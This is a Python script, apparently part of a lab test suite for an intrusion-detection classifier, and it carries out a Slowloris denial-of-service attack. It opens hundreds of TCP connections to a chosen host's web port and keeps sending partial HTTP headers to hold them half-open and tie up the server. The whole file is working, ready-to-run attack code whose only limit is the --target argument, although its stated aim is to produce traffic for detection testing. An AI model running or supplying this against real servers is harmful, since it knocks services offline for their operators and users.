#!/usr/bin/env python3
"""DoS_Slowloris generator — many half-open HTTP connections, partial headers.

Opens many TCP connections to the victim's web port and trickles partial HTTP
headers slowly, never completing the request, to tie up the server. Uses REAL
TCP sockets (real source IP) because the connection must stay open — unlike the
spoofed scripts. The attacker IP is whitelisted in the lab, so it won't be
blocked, but the slow-loris flow pattern (long duration, low bytes/sec, many
concurrent conns to one port) is what the model/signatures classify.

  python3 scripts/testing/attack_slowloris.py --target 192.168.20.50 --port 80 \
          --connections 200 --duration 40

Runs anywhere with Python 3 (no scapy/Npcap). Ctrl+C to stop early.
"""
import argparse
import random
import socket
import sys
import time


def run(target, port, connections, duration, interval):
    print("=" * 70)
    print(f"  DoS_Slowloris -- {target}:{port} | {connections} koneksi | {duration}s")
    print(f"  (REAL source IP; attacker whitelisted -> deteksi tanpa block)")
    print("=" * 70)
    socks = []
    for i in range(connections):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(4)
            s.connect((target, port))
            # Partial request line + one header, NO terminating blank line.
            s.send(f"GET /?{random.randint(0,99999)} HTTP/1.1\r\n".encode())
            s.send(f"Host: {target}\r\n".encode())
            s.send(f"User-Agent: Mozilla/5.0 (slowloris-lab)\r\n".encode())
            socks.append(s)
        except OSError:
            pass
        if (i + 1) % 50 == 0:
            print(f"  [+] {len(socks)} koneksi terbuka")
    print(f"[+] {len(socks)} koneksi half-open. Menjaga tetap hidup {duration}s...")

    end = time.time() + duration
    try:
        while time.time() < end and socks:
            alive = []
            for s in socks:
                try:
                    # Trickle one more partial header to keep the connection busy.
                    s.send(f"X-a{random.randint(0,9999)}: {random.randint(0,9999)}\r\n".encode())
                    alive.append(s)
                except OSError:
                    pass
            socks = alive
            print(f"  [~] {len(socks)} koneksi masih hidup")
            time.sleep(interval)
    except KeyboardInterrupt:
        print("\n[!] dihentikan.")
    finally:
        for s in socks:
            try:
                s.close()
            except OSError:
                pass
    print(f"[DONE] Slowloris selesai. Harapan: kelas DoS_Slowloris / alert DoS.")
    print(f"       Verifikasi: dashboard Alerts, atau sagedral-ml.log sesi ini.")


def main():
    p = argparse.ArgumentParser(description="DoS_Slowloris (real-socket) lab generator")
    p.add_argument("--target", "-t", required=True)
    p.add_argument("--port", "-p", type=int, default=80)
    p.add_argument("--connections", "-c", type=int, default=200)
    p.add_argument("--duration", "-d", type=int, default=40)
    p.add_argument("--interval", type=float, default=10.0, help="detik antar trickle header")
    a = p.parse_args()
    run(a.target, a.port, a.connections, a.duration, a.interval)


if __name__ == "__main__":
    main()
